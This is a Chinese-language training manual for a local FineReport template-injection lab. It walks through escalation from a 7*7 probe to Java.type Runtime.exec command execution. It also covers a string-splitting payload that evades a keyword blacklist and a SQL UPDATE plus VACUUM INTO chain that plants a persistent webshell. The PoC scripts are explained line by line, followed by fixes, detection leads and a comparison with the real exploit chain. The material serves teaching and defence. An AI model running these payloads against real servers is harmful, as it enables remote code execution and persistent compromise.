# FineReport 模板注入练习手册

配套靶场：`~/代码库/靶场/finereport-ssti/`（独立 compose，不并入根编排）

---

## 写在前面

帆软 FineReport 是商业报表软件，没有公开 jar，也没有免费 Docker 镜像。
想在本机练它的模板注入，只有两条路：搞到授权镜像搭真实环境，或者自己模拟引擎。
这个靶场走第二条。

模拟的核心是抓住帆软最容易出事的那一个设计：**报表模板同时是展示配置和可执行表达式**。
单元格里的 `${...}` 会在渲染时被求值，如果用户输入进了表达式源码，服务端模板注入（SSTI）
就成立了。靶场用 JDK 8 的 Nashorn 脚本引擎扮演帆软表达式引擎的角色——
两者都能求值表达式、都能调用 Java 类、都能调内置函数，所以绕过手法是相通的。

这份手册要做完五件事：

- 把 `${7*7}` 到写入 webshell 之间的每一跳拆开，知道每一跳是谁做的
- 五关递进：探测 → 读文件 → RCE → 黑名单绕过 → SQL 写 shell → 修复对照
- 把 8 个 POC 脚本逐个拆开，看懂每一行在干什么（第 3 节）
- 打掉几个很常见的错误结论（第 4 节，附错误结论原文和实测反证）
- 把靶场链路和真实帆软漏洞链逐项对照，说清哪些像、哪些是简化（第 5 节）

**前置**：知道 HTTP query 参数是什么、能看懂一点 Java / JavaScript 字符串拼接即可。
不需要懂帆软产品，也不需要懂 SQL——`VACUUM INTO` 在第二节会讲清楚。

文中标注「源码」的是读代码得出的，标注「实测」的是在本机跑出来的，两者不混。
实测环境：macOS arm64 / Docker 29.7.2 / `eclipse-temurin:8-jdk` / sqlite-jdbc 3.45.3.0，
2026-11-23。

---

## 0. 三分钟把环境跑起来

```bash
cd ~/代码库/靶场
./finereport-ssti/up.sh
```

`up.sh` 做三件事：构建镜像 → 启动三个 JVM → 确认端口就绪。
本机 buildx 默认会因为 `~/.docker/buildx` 不可写报 `operation not permitted`，
脚本已封装三级回退，不用手动配 `BUILDX_CONFIG`。

起来之后：

```
[+] 就绪：
   L1/L2/L4  vuln     http://127.0.0.1:19180/
   L3        filtered http://127.0.0.1:19181/
   L5        patched  http://127.0.0.1:19182/
```

三个端口是同一个容器里的三个 JVM（`app/start.sh`，源码），区别只在 mode：

- `19180` → `vuln`：无过滤，Nashorn 完全开放
- `19181` → `filtered`：加了一层天真黑名单
- `19182` → `patched`：类白名单 + 禁用 `FILE()` + SQL 只读

一键回归（四个 flag 全拿到算通过）：

```bash
python3 finereport-ssti/poc/verify.py
```

停：

```bash
docker compose -f finereport-ssti/compose.yml down
```

> 19180 的 payload 是真能在容器里执行命令、往磁盘写文件的。所有端口只绑
> `127.0.0.1`，别改成 `0.0.0.0`，别放进多人可访问的网络。

---

## 1. 原理：五句话钉死

### 1.1 报表模板不是纯数据

很多人对"模板注入"的印象停留在 `${name}` 这种简单变量替换。但企业级报表引擎
的模板要复杂得多：它要支持条件格式、聚合计算、数据集查询、超链接跳转。
也就是说模板里嵌了一门**表达式语言**。

帆软的 `.cpt` / `.frm` 文件就是这样。单元格内容支持 `${...}`，渲染时由
`com.fr.script.Calculator#evalValue` 求值。这是产品特性，不是漏洞——
漏洞是"用户可控的数据进了表达式源码"。

靶场的模板在 `app/templates/sales.cpt`（源码），最后一行单元格是：

```xml
<C r="4" c="2"><O>${param}</O></C>
```

### 1.2 漏洞点只有一行

`Main.java` 的 `renderReport()`（源码）：

```java
String effective = param;
if ("filtered".equals(mode)) {
    effective = BLACKLIST.matcher(param).replaceAll("");
}
String injected = tpl.replace("param", effective);
String rendered = evalAll(injected, mode);
```

请求参数 `param` 被字符串替换进 `${...}` 里，然后 `evalAll()` 扫描模板，
把每个 `${...}` 交给 `ScriptEngine.eval()`。

于是 `?param=7*7` 拼出 `${7*7}`，渲染结果里那个单元格变成 `49`（实测）。
整个靶场的入口就是这一处，后面四关都是在这个入口上叠加能力。

注意 payload **不要自己套 `${}`**——模板已经提供了外层大括号，
再套一层会变成 `${${7*7}}`，引擎会报语法错。

### 1.3 引擎能力面决定危害上限

确认表达式会求值之后，下一个问题是：引擎给了脚本什么能力？

靶场在 `createEngine()`（源码）里注册了三个内置函数：

- `FILE(path)`：读服务端文件
- `SQL(conn, sql)`：在 `FRDemo` 这个 SQLite 库上执行 SQL
- `ENV(name)`：读环境变量

再加上 Nashorn 自带的 `Java.type(...)`，脚本能直接拿到任意 Java 类。

这就是 SSTI 严重性的来源：**注入点本身只是"能算表达式"，但引擎的能力面
把"算表达式"变成了"读文件、执行 SQL、调 Java 类"**。
如果引擎只支持四则运算，同样的注入点危害就有限得多。

### 1.4 从注入到 getshell

真实帆软漏洞里最有代表性的一招是 `VACUUM INTO`：

- SQLite 3.27+ 支持 `VACUUM INTO 'path'`，把整个数据库导出到指定文件
- 攻击者先 `INSERT` 一行含 JSP 木马的数据
- 再 `VACUUM INTO '../webapps/webroot/shell.jsp'`
- 数据库文件本身是二进制，但 Tomcat 解析 JSP 时会跳过非脚本文本、
  只执行 `<% ... %>` 里面的代码

靶场照搬了这个思路，只是把 JSP 换成了模板片段：

- `t_shell` 表里预置一行带标记的模板内容
- 攻击者 `UPDATE` 这行内容，塞进恶意表达式
- `VACUUM INTO '/app/webroot/shell.cpt'` 导出
- 访问 `/webroot/shell.cpt`，服务端抠出标记之间的表达式再求值
  （源码里的 `renderShell()`），等价于 JSP 容器执行 shell

### 1.5 五句话总结

- 漏洞根因：用户可控数据被字符串拼进表达式源码
- 严重性来源：表达式引擎能调 Java 类、能调内置函数
- 探测方法：`7*7` 看回显有没有 `49`
- 持久化手法：`VACUUM INTO` 把内容写到 Web 可达目录
- 修复方向：砍能力（沙箱/白名单），不是砍字符（黑名单）

---

## 2. 逐关实战

### L1 · 探测与读文件（19180）

先确认注入：

```bash
python3 finereport-ssti/poc/01_probe.py
```

payload 是 `7*7`，实测回显的关键单元格：

```
注入单元格的计算结果: 49
```

`49` 出现，说明 `${...}` 真被求值了。这一步没有任何副作用。

然后调内置函数读文件：

```bash
python3 finereport-ssti/poc/02_file_read.py
```

payload：`FILE("/flag_l1")`，实测：

```
注入单元格的计算结果: FLAG{fr_ssti_7x7_probe_2026}
```

**要点**：这一步还没执行命令。`FILE()` 是服务端注册进引擎的函数，
设计初衷是让报表能读模板文件——只是路径可控之后就变成了任意文件读取。

### L2 · 表达式引擎 RCE（19180）

```bash
python3 finereport-ssti/poc/03_rce.py
```

payload（由 `_util.js_exec()` 生成）：

```javascript
new (Java.type("java.util.Scanner"))(
  Java.type("java.lang.Runtime").getRuntime().exec("cat /flag_l2").getInputStream()
).next()
```

拆开看：

- `Java.type("java.lang.Runtime")` 拿到 `Runtime` 类
- `.getRuntime().exec(...)` 执行命令，返回 `Process`
- `.getInputStream()` 拿到 stdout
- 用 `Scanner(...).next()` 读第一个 token（flag 是单行、无空格，正好一个 token）
- 最外层 `new (...)` 是因为 `Scanner` 要构造

实测：

```
注入单元格的计算结果: FLAG{fr_expr_java_type_rce_2026}
```

**要点**：从"读文件"到"执行命令"没有本质跨越，只是换了个内置能力。
如果引擎不让脚本碰 `Java` 对象，这一关就不成立。

### L3 · 绕过黑名单（19181）

```bash
python3 finereport-ssti/poc/04_bypass.py
```

`filtered` 模式在拼模板前会删除这些连续字样（源码里的 `BLACKLIST`）：

```
Runtime / getRuntime / ProcessBuilder / Java.type / exec / Scanner / java.lang
```

绕过思路：JavaScript 是真正的编程语言，字符串能拼接、属性能用下标访问。
让 payload 里永远不出现完整的敏感词：

```javascript
new (Java["type"]("java.util.Sc"+"anner"))(
  Java["type"]("java.la"+"ng.R"+"untime")["get"+"Run"+"time"]()
  ["ex"+"ec"]("cat /flag_l3").getInputStream()
).next()
```

对应关系：

- `Java.type` → `Java["type"]`
- `java.lang` → `"java.la" + "ng"`
- `Runtime` → `"R" + "untime"`
- `getRuntime()` → `["get" + "Run" + "time"]()`
- `exec(...)` → `["ex" + "ec"](...)`
- `Scanner` → `"java.util.Sc" + "anner"`

实测：

```
注入单元格的计算结果: FLAG{fr_blacklist_bypass_js_2026}
```

**要点**：过滤发生在字符串层，拼接发生在求值层。两者不在同一抽象层，
所以基于关键字的绕过是必然的，不是运气好。

### L4 · SQL 注入 + VACUUM INTO 写 shell（19180）

```bash
python3 finereport-ssti/poc/05_sql_chain.py
```

三步，每步都是一次独立的表达式注入：

第一步，改 `FRDemo.t_shell` 里的内容：

```
SQL("FRDemo", "UPDATE t_shell SET content='<!--FR_SHELL_START-->...恶意表达式...<!--FR_SHELL_END-->'")
```

第二步，把整个数据库导出成文件：

```
SQL("FRDemo", "VACUUM INTO '/app/webroot/shell.cpt'")
```

第三步，访问落地文件：

```
GET http://127.0.0.1:19180/webroot/shell.cpt
```

实测：

```
[1/3] SQL() 返回: OK
[2/3] SQL() 返回: OK
[3/3] HTTP 200: [shell executed] FLAG{fr_vacuum_into_webshell_2026}
```

落地文件在 `finereport-ssti/app/webroot/shell.cpt`，挂载到宿主机了，
可以用编辑器打开看——它不是文本 shell，是 SQLite 数据库文件，
恶意表达式藏在其中一行里。再访问一次 URL，flag 仍然在。

**要点**：L2 是一次性注入，请求结束就没了；L4 在磁盘上留下了可反复触发的
后门。请求参数过滤器管不到一个已经落地的文件被读取执行——这就是持久化
比一次性 RCE 更麻烦的原因。

### L5 · 修复对照（19182）

```bash
python3 finereport-ssti/poc/06_patched.py
```

 patched 模式做了三件事，都是**从能力层面删掉**：

- Nashorn `ClassFilter`：脚本只能通过 `Java.type` 访问一张小类白名单，
  `java.lang.Runtime` 根本不会被交给脚本
- `FILE()` 直接返回错误（它是注册进引擎的对象，不走 `Java.type`，
  光靠类白名单拦不住）
- `SQL()` 只放行 `SELECT`，`UPDATE` / `VACUUM INTO` 一概拒绝

实测四项：

```
[+] 正常算术表达式仍然工作          单元格=49
[+] FILE() 读文件被禁用              单元格=ERR: FILE() disabled in patched mode
[+] Java.type(Runtime) 被类白名单挡住 单元格=ERR:RuntimeException: ... ClassNotFoundException: java.util.Scanner
[+] SQL 写文件被拒绝                 单元格=ERR: SQL read-only in patched mode
```

**要点**：业务没坏（`7*7` 照算），攻击面却真的收窄了。对比 L3——
黑名单挡不住 JS 拼接，类白名单挡得住，因为它限制的是"能拿到什么"，
而不是"写了什么字符"。

---

## 3. 脚本逐个拆：从整体到一行

`poc/` 目录里一共 8 个文件，分三层：

- **底座** `_util.py`：封装修 HTTP、解析回显、拼 payload，其他脚本都 import 它
- **关卡脚本** `01` ~ `06`：一关一个，每个都短，只干自己的事
- **总调度** `verify.py`：先清场，再依次跑 01~06，最后汇总 flag

全部只用 Python 标准库。`urllib` 发请求、`re` 解析回显、`subprocess` 起子进程，
没有 requests，换台机器也不会 `ModuleNotFoundError`。

下面按「脚本整体干什么 → 拆到函数 → 拆到变量 → 单独讲一个语法点」的顺序来。
先记住一条主线：**所有关卡脚本的流程都是「拼 payload → 调 `report()` 发出去 →
`cell()` 抠出计算的单元格 → `find_flag()` 找 flag」**，差异只在 payload 是什么、
打哪个端口。

---

### 3.1 `_util.py`：公共底座

这个文件不直接打靶，它是被其他 7 个文件 import 的工具箱。打开它先看最上面三个常量：

```python
VULN = "http://127.0.0.1:19180"      # vuln，无过滤
FILTERED = "http://127.0.0.1:19181"  # 天真黑名单
PATCHED = "http://127.0.0.1:19182"   # ClassFilter + SQL 只读
```

三个端口对应三种防护强度，脚本靠选哪个常量决定打哪一关。把它们提成常量而不是
写死在每个脚本里，改端口时只改这一处。

接着是 `FLAG_RE = re.compile(r"FLAG\{[^}]*\}")`。这是全篇唯一用到的正则之一，
意思是「以 `FLAG{` 开头、中间是任意非 `}` 字符、以 `}` 结尾」。`[^}]` 里的 `^`
在方括号内表示"取反"，所以是"除右花括号外的任意字符"。`*` 表示重复任意多次。

**函数逐个看：**

**`report(base, param, name="sales", timeout=20)`** —— 发一次报表请求。

```python
url = base + "/report?" + urllib.parse.urlencode({"name": name, "param": param})
```

`urlencode` 把字典变成 `name=sales&param=xxx`，**并自动做 URL 编码**。这一步很关键：
你的 payload 里有 `"`、`(`、`+`、`$` 这些字符，直接拼进 URL 会被浏览器/服务端当成
特殊符号（比如 `+` 会变成空格）。`urlencode` 帮你全转成 `%22`、`%28` 这种形式。
上一节手工打法里 L4 那条巨长的编码 URL，就是这个函数替你生成的。

后面三层异常处理是标准套路：

```python
try:
    with urllib.request.urlopen(url, timeout=timeout) as r:
        body = r.read().decode("utf-8", "replace")
except urllib.error.HTTPError as e:      # 服务端返回 4xx/5xx
    body = e.read().decode("utf-8", "replace")
except OSError as e:                     # 连接不上、超时
    body = "ERR: %s" % e
```

分别处理「正常回显」「HTTP 报错但能读到 body」「根本连不上」三种情况。这样即使
靶场没起，脚本也只是返回一段 `ERR:` 文本，不会直接抛异常崩掉——你在回显里
就能看到原因。

**语法点：`with` 语句。** `with ... as r:` 会在代码块结束后自动调用 `r.close()`
关闭连接，不用手动写。即使中间报错也会关。这是处理文件、网络连接时的标准写法。

**`parse(body)`** —— 把回显文本切成字典。

服务端返回的是这种格式：

```
label=vuln-19180
mode=vuln
name=sales
param=7*7
rendered=<?xml ... 二十多行模板 ... ?>
```

前四个字段一行一个，好取：

```python
for key in ("label", "mode", "name", "param"):
    m = re.search(r"^%s=([^\n]*)" % key, body, re.M)
    if m:
        fields[key] = m.group(1)
```

`re.M` 是多行模式，让 `^` 能匹配每一行的开头而不只是整段文本的开头。
`([^\n]*)` 是"抓到换行前的所有字符"。`m.group(1)` 取的就是括号里抓到的那部分。

`rendered` 必须单独处理，这是踩过坑的地方：

```python
i = body.find("\nrendered=")
if i >= 0:
    fields["rendered"] = body[i + len("\nrendered="):].rstrip("\n")
```

**语法点：切片 `[start:]`。** 意思是"从 `start` 一直取到字符串末尾"。
这里从 `\nrendered=` 后面开始，把后面二十多行 XML 全收进来。早期版本只取了
`rendered=` 后第一行，结果 flag 在模板中间的单元格里，全被截掉——四个脚本
同时报"没拿到 flag"，但靶场其实是好的。这个坑提醒你：**解析回显时先看清数据
是单行还是多行**，别想当然。

**`cell(rendered)`** —— 从二十多行 XML 里只抠出最后那个单元格。

```python
cells = re.findall(r"<O>(.*?)</O>", rendered or "", re.S)
return cells[-1].strip() if cells else (rendered or "").strip()
```

- `re.findall` 返回所有匹配结果的**列表**，这里就是模板里每个 `<O>...</O>` 的内容
- `(.*?)` 用的是非贪婪匹配——不加 `?` 的话会一路吃到最后一个 `</O>`，把中间
  所有单元格连成一大串
- `re.S` 让 `.` 也能匹配换行符（默认 `.` 不匹配换行）
- `cells[-1]` 取列表最后一个元素，正是被注入的 `${param}` 那个单元格
- `rendered or ""` 是防止 `None` 传进来报错：`or` 遇到假值会返回右边的空字符串

**`js_exec(cmd)`** —— 生成 RCE 的 payload 字符串。

```python
return ('new (Java.type("java.util.Scanner"))('
        'Java.type("java.lang.Runtime").getRuntime().exec("%s").getInputStream()'
        ').next()' % cmd)
```

**语法点一：相邻字符串字面量自动拼接。** 三行带引号的字符串紧挨着写，Python 会
自动把它们连成一个字符串。这样 long payload 可以按语义断行，不用写一堆 `+`。

**语法点二：`%` 格式化。** 字符串里的 `%s` 是个占位符，最后的 `% cmd` 把命令填进去。
`cmd` 传 `"cat /flag_l2"` 就生成一条完整的 RCE payload。做成函数的好处是：
L2 打 flag_l2、L4 打 flag_l4、L5 测 patched，只改一行调用参数。

这里选 `Scanner(...).next()` 而不是更常见的 `useDelimiter("\\A")`，是因为后者
在 SQL 字符串里嵌 JS 时要做好几层反斜杠转义，极容易写错（L4 会讲）。

**`sql(statement, base=VULN)`** —— 通过表达式注入调帆软内置 `SQL()` 函数。

```python
escaped = statement.replace("\\", "\\\\").replace('"', '\\"')
return report(base, 'SQL("FRDemo", "%s")' % escaped)
```

**语法点：转义的顺序不能反。** 先把反斜杠 `\` 变成 `\\`，再把双引号 `"` 变成 `\"`。
因为 payload 里的 JS 代码带双引号，而整个 SQL 语句在 Java 里是用双引号包起来的
字符串，内部的双引号必须转义成 `\"`。如果顺序反了，刚加的 `\` 会被第二次
`replace` 再转义一次，就错了。

**`get(url, timeout=15)`** —— 最简单的 GET，返回 `(状态码, 正文)` 二元组。
只在 L4 第三步访问落地的 shell 时用。

---

### 3.2 `01_probe.py`：最小闭环

整体就干一件事：发 `7*7`，看回显有没有 `49`。它是所有关卡脚本的模板，
结构最干净，先把这个看懂，后面几个都是往里换 payload。

```python
from _util import VULN, cell, report

PAYLOAD = "7*7"
```

**语法点：`from _util import ...`。** 从同目录的 `_util.py` 里只导入用到的三个名字。
注意 `_util.py` 前面有下划线，这是约定俗成的"内部模块"命名，表示它是给别人
import 的，不打算直接运行。

`PAYLOAD` 提成常量放在文件顶部，改 payload 时一眼能找到，不用翻整个文件。

main() 里的核心三行：

```python
d = report(VULN, PAYLOAD)                  # 发请求，得到字典
value = cell(d.get("rendered", ""))        # 抠出计算的单元格
if "49" not in value:                      # 判断是否注入成功
```

`d.get("rendered", "")` 用 `get` 而不是 `d["rendered"]`，是因为万一响应里没有
这个字段（比如靶场挂了返回 404），`get` 会返回空字符串，而 `[]` 会直接抛
`KeyError` 让脚本崩掉。做健壮性处理时用 `get`。

最后两行是 Python 脚本的标准结尾：

```python
if __name__ == "__main__":
    sys.exit(main())
```

**语法点：`__name__` 是什么。** Python 直接运行一个文件时，它的 `__name__` 变量
等于字符串 `"__main__"`；如果是被别的文件 import 进去的，`__name__` 等于模块名
（这里是 `_util`）。所以这个 `if` 的意思是"只有直接运行我才执行 main()，
被别人 import 时别乱跑"。`sys.exit(main())` 把 main 的返回值当退出码：返回 0
表示成功，返回 1 表示失败——`verify.py` 就是靠这个判断哪一关没过。

---

### 3.3 `02_file_read.py`：把 payload 换成内置函数

和 01 的结构几乎一样，只换了两个地方：

```python
PAYLOAD = 'FILE("/flag_l1")'
...
flag = find_flag(value)
if not flag:
    return 1
print("[+] L1 flag: %s" % flag)
```

**语法点：字符串里引号冲突时换外壳。** payload 里有双引号，所以外层用单引号
包住整个 Python 字符串：`'FILE("/flag_l1")'`。如果外层也用双引号，就得写成
`"FILE(\"/flag_l1\")"`，多一堆反斜杠。以后看到单引号包着含双引号的字符串，
第一反应应该是"作者在用单引号躲转义"。

`find_flag(value)` 返回的是正则匹配到的 `FLAG{...}` 字符串，找不到返回 `None`。
`if not flag` 既挡住了 `None`，也挡住了空字符串，这是 Python 里判断"有没有拿到"
的常见写法。

---

### 3.4 `03_rce.py`：命令由函数拼出来

整体：用 `js_exec()` 生成 RCE payload，打 vuln 端口。

```python
CMD = "cat /flag_l2"
...
payload = js_exec(CMD)
```

这里不自己写长 payload，而是把命令单独放 `CMD`，交给 `_util.js_exec()` 拼。
留意这个设计：**L2 打 flag_l2、L5 测 patched 服务，都是改 `CMD` 这一行**，
不用碰那串 Java 调用。一个函数被多处复用时，参数化能省掉大量重复代码。

其余部分和 02 完全同构：`report` → `cell` → `find_flag` → 判断 → 打印。
对比着看你会发现，所谓"五关"在代码层面的差别其实很小——**变的是 payload
和端口，不变的是这套收发流程**。

---

### 3.5 `04_bypass.py`：多段字符串拼接 + 看过滤后的参数

整体：把 RCE payload 拆碎，打 filtered 端口。

```python
PAYLOAD = (
    'new (Java["type"]("java.util.Sc"+"anner"))('
    'Java["type"]("java.la"+"ng.R"+"untime")["get"+"Run"+"time"]()'
    '["ex"+"ec"]("cat /flag_l3").getInputStream()'
    ').next()'
)
```

这里用了两次"拼接"：Python 层用相邻字符串字面量把四行连成一个 payload；
JavaScript 层用 `+` 把 `java.la` 和 `ng` 拼成 `java.lang`。两层拼接目的不同：
Python 那层只是为了代码好看，JS 那层是为了躲黑名单。

main() 里比别的脚本多打印了一行：

```python
print("  服务端收到的 param: %s" % d.get("param", "")[:120])
```

**语法点：切片 `[:120]` 取前 120 个字符。** `d["param"]` 是服务端回显的、
**经过黑名单删除后**的参数值。把它和原始 payload 对照，能亲眼看到 `Runtime`、
`exec` 这些词被删掉了——这正是这一关要证明的事。截前 120 字符是因为 payload
很长，全打出来刷屏，前面这段已经足够看清绕过效果。

---

### 3.6 `05_sql_chain.py`：三步串联，还要检查中间结果

整体：连续三次请求完成写 shell。它是唯一一个 main() 里有多个阶段的脚本。

```python
expr = js_exec("cat /flag_l4")
content = "<!--FR_SHELL_START-->%s<!--FR_SHELL_END-->" % expr
```

先在 Python 这边把恶意表达式和 HTML 标记拼好，存进 `content`。
注意这里用的是**单引号包 SQL 内容的策略**——`js_exec()` 生成的表达式里
只有双引号，没有单引号，所以能直接塞进 SQL 的 `'...'` 里。这个细节是前面
`js_exec()` 特意避开 `useDelimiter("\\A")`（带反斜杠）的原因之一。

三步各自检查：

```python
r1 = sql("UPDATE t_shell SET content='%s'" % content)
...
r2 = sql("VACUUM INTO '/app/webroot/shell.cpt'")
out2 = cell(r2.get("rendered", ""))
if "ERR" in out2:
    return 1
...
status, body = get(SHELL_URL)
```

- 第一步 `UPDATE` 把内容写进数据库
- 第二步 `VACUUM INTO` 导出成文件。**必须检查 `ERR`**：如果 `shell.cpt` 已经
  存在（比如上一轮跑过没清），SQLite 会报 `output file already exists`，
  导出失败。`verify.py` 一开头调 `setup.sh` 就是为了删掉它
- 第三步 `get()` 访问落地文件

**语法点：元组解包 `status, body = get(SHELL_URL)`。** `get()` 返回的是
`(状态码, 正文)` 这样的二元组，这行代码一次性把两个值分别赋给两个变量，
比 `r = get(...); status = r[0]; body = r[1]` 简洁。

---

### 3.7 `06_patched.py`：把断言收进列表统一判定

整体：发四次请求，每项判"成功/失败"，最后汇总。它不找 flag，而是验证
**flag 拿不到**。

先看main 外面这个全局变量：

```python
checks = []
```

配合一个往里追加结果的函数：

```python
def check(name, ok, detail):
    checks.append((name, ok, detail))
    print("  [%s] %s" % ("+" if ok else "-", name))
```

**语法点一：`"+" if ok else "-"`。** 这是 Python 的条件表达式（三目运算符），
`ok` 为真取 `+`，为假取 `-`。写成一行比 `if/else` 块更紧凑。

**语法点二：`checks.append((name, ok, detail))`。** 追加进去的是一个元组
（圆括号包的三项），不是三个独立元素。所以后面取值时要用 `for n, ok, _ in checks`
一次拆三个。

四项检查的模式都一样，比如：

```python
v = cell(report(PATCHED, 'FILE("/flag_l4")').get("rendered", ""))
check("FILE() 读文件被禁用", find_flag(v) is None, "单元格=%s" % v)
```

注意这里把 `report()` → `.get()` → `cell()` 三层调用**串在一行**了。拆开写就是
那三行，效果一样。初学者如果觉得绕，可以自己在纸上把它们拆成三行读。

第二项用 `find_flag(v) is None` 判断"没拿到 flag"——注意这里用 `is None` 而不是
`== None`。Python 里判空值用 `is` 更规范，因为 `None` 是单例对象。

最后汇总：

```python
failed = [n for n, ok, _ in checks if not ok]
```

**语法点：列表推导式。** 一行代码遍历 `checks`，只留下 `not ok`（失败）的那些，
取出名字 `n`。等价于一个 for 循环加 if 判断，但只需一行。`_` 是约定俗成的
"这个位置的值我不用"——这里是 `detail`，判定失败名单时用不到它。

---

### 3.8 `verify.py`：总调度

整体：清场 → 依次跑 6 个脚本 → 汇总 flag 和失败项。

先算路径：

```python
HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
```

**语法点：`__file__` 是当前脚本的路径。** `os.path.abspath()` 把它变成绝对路径，
`dirname()` 取所在目录。`HERE` 就是 `poc/`，`ROOT` 是上一级 `finereport-ssti/`。
这样无论你在哪个目录敲 `python3 verify.py`，它都能找到同目录的其他脚本和
上一级的 `setup.sh`——不会因为你 `cd` 到别处就找不到文件。

`SCRIPTS` 是一个二元元组列表，每项「文件名 + 中文标题」，既当执行清单又当输出标题。

核心循环：

```python
r = subprocess.run([sys.executable, script], cwd=HERE,
                   capture_output=True, text=True)
print(r.stdout, end="")
if r.returncode != 0:
    failed.append(title)
```

**语法点一：`subprocess.run()` 起子进程。** 第一个参数是命令列表，
`[sys.executable, script]` 相当于在终端敲 `python3 01_probe.py`。
`sys.executable` 是**当前正在用的 Python 解释器路径**，比写死 `"python3"` 更稳。

**语法点二：`capture_output=True` 把子进程的输出抓回来**，不让它直接刷屏幕；
`text=True` 让抓到的 bytes 自动解码成字符串。抓回来之后脚本自己 `print(r.stdout)`
统一输出，这样每关的标题和结果能排在一起。

**语法点三：`returncode` 是子进程的退出码。** 就是各关脚本末尾 `sys.exit(main())`
返回的那个值。0 表示通过，非 0 表示这一关失败了，`failed.append(title)` 把它记下来。

最后收 flag：

```python
for line in r.stdout.splitlines():
    if "flag:" in line.lower() and "FLAG{" in line:
        flags.append(line.strip())
```

逐行扫输出，凡是同时含 `flag:`（小写化后判断，兼容 `FLAG:` 和 `flag:`）和
`FLAG{` 的，就认为是抓到一个 flag，存起来最后统一打印。`strip()` 去掉首尾空白。

---

### 3.9 一图记住调用关系

- `verify.py` → 先 `bash setup.sh` 清场
- `verify.py` → 依次启动 `01` ~ `06`（靠 `subprocess`）
- 每个关卡脚本 → `from _util import ...`
- `report()` → `urlencode` 编码 payload → 发 HTTP → `parse()` 切字段
- `cell()` → 从多行 XML 抠出最后一个 `<O>` → `find_flag()` 找 flag
- L4 额外多一条线：`sql()` → 写库 + 导出 → `get()` 访问落地 shell

看懂这张关系，再回头看任何一个关卡脚本，就只剩「它把 payload 换成了什么」
这一个问题了。

---

## 4. 认知纠错：四条错误推理链

这一节保留完整的错误结论原文和实测反证。这些不是假设的靶子，
而是学 SSTI 时很自然会得出的结论。

### 错误 1：「模板注入就是 SQL 注入，防住单引号就行」

推理过程大概是：报表要查数据库，参数拼进 SQL，所以是 SQLi；
SQLi 的万能防御是预编译/过滤引号，所以把 `'` 过滤掉就没事了。

**错在哪**：注入发生在表达式层，不是 SQL 层。`7*7` 里一个引号都没有，
照样被算成 49（L1 实测）。SQL 只是引擎暴露的其中一种能力，
不是注入本身。按 SQLi 的思路去过滤引号，对 `${Java.type(...)}` 毫无作用。

**实测反证**：`param=7*7` → 单元格 `49`，全程没有任何引号。

### 错误 2：「加个 WAF 黑名单，把 Runtime、exec 过滤掉就安全了」

推理过程：RCE payload 里必然有 `Runtime` 和 `exec`，
拦住这两个词就拦住了 RCE。L3 的 filtered 模式就是按这个思路实现的。

**错在哪**：JavaScript 的字符串可以拼接、对象属性可以用下标访问。
过滤器删的是字符序列，脚本用的是语言语义。
`"java.la"+"ng.R"+"untime"` 在过滤阶段是三段无害字符串，
在求值阶段拼成 `java.lang.Runtime`。

**实测反证**：L3 的完整 payload 不含任何敏感词原文，依然拿到 flag。

### 错误 3：「禁用了 FILE()，攻击者就读不到服务器文件了」

推理过程：任意文件读取是 `FILE()` 造成的，把这个函数删掉/禁用，
信息泄露就堵住了。

**错在哪**：读文件不止一条路。`Java.type("java.lang.Runtime")` 能执行命令，
`cat /flag` 一样读出来；`java.nio.file.Files` 也能直接读。
只堵一个函数，攻击者换一条能力路径就行。

**实测反证**：L2 完全没有调用 `FILE()`，用 `Runtime.exec("cat /flag_l2")`
照样拿到 flag。L5 因此同时做了三件事，而不是只禁 `FILE()`。

### 错误 4：「VACUUM INTO 只是数据库备份功能，跟 getshell 没关系」

推理过程：这是 SQLite 的合法导出命令，文档里写的是备份用途，
不该算漏洞。

**错在哪**：判断危害要看**能力落到哪里**。"把内容写到任意路径"这个原语，
落在临时目录是备份，落在 Web 容器能解析的目录就是写 webshell。
数据库文件里的二进制内容不影响 JSP 引擎执行其中的 `<% %>` 片段，
这正是真实帆软漏洞里用 `VACUUM INTO` 而不用普通文件写入的原因——
后者往往被禁用或被监控。

**实测反证**：L4 只用两条 SQL 语句就在 `webroot` 落了文件，
访问一次出 flag，反复访问都在。

---

## 5. 对照真实帆软漏洞链

公开资料里，针对 FineReport `/webroot/decision/nx/report/v9/largedataset/export/excel`
等接口的利用链大致是：

- 获取 sessionId（早期版本可直接从特定接口拿到；新版本加了
  `ReportTemplateRequestChecker` 拦截器，需要换未被检查的参数构造请求）
- 请求导出接口，通过 `params` 传入精心构造的 XML 序列化对象
- 最终调到 `com.fr.script.Calculator#evalValue` 执行帆软表达式
- 用帆软内置 SQL 函数执行 SQLite 语句
- 核心绕过：用 `VACUUM INTO "../webapps/webroot/shell.jsp"` 代替被禁用的
  传统写文件方法（因为需要多条 SQL，还会用 `||` 连接多个函数一次发包）
- 访问 `shell.jsp` 拿到服务器权限

靶场里的对应关系：

- `report?param=` ↔ 导出接口的 `params`（都是"用户可控内容进入表达式"）
- Nashorn `ScriptEngine.eval()` ↔ `Calculator#evalValue`
- `SQL("FRDemo", ...)` ↔ 帆软内置 SQL 函数
- `VACUUM INTO '/app/webroot/shell.cpt'` ↔ 完全同款招式，只是目标扩展名不同
- `renderShell()` 再求值 ↔ Tomcat 解析执行 `shell.jsp`

**差异（必须说清）**：

- 靶场省略了 sessionId 获取、XML 序列化、拦截器绕过这些前序环节——
  它们是特定版本的工程细节，不是 SSTI 原理本身
- 靶场的表达式语言是 JavaScript，真实帆软是它自己的表达式语法；
  具体 payload 不能照搬，但"字符串拼接绕过过滤"的思路通用
- 靶场的落地文件是模板片段、由本程序再求值；真实环境是 JSP、由 Tomcat 执行
- 真实环境里往往还要处理"INSERT 被禁用""数据库数据太多"等实际问题，
  靶场把 `t_shell` 预置好了，让你专注在注入链本身

---

## 6. 修复与排查

**根因修复**：不要让用户可控数据进入表达式源码。
如果业务确实需要动态表达式，必须用受限引擎 + 类白名单 + 函数白名单，
并且明确禁止文件与进程相关能力。L5 演示的就是这个方向。

**纵深防御**：

- 报表服务不该有写 Web 目录的权限——即使被注入，也落不了 shell
- 报表中间件不要直接暴露在公网/办公网，放 DMZ 或做网络微隔离
- WAF 可以兜底，但只能当最后一道：L3 已经证明关键字黑名单会被绕过

**排查线索**：

- Web 日志里关注导出接口（`export/excel`、`ReportServer`）的异常参数
- Web 目录里突然多出来的 `.jsp` / 异常文件
- 异常的 sessionId 申请行为
- 数据库里被改动的模板/数据集内容

---

## 7. 边界

本靶场仅用于本地授权环境下的学习与防御研究。L2/L3/L4 的 payload 会在容器里
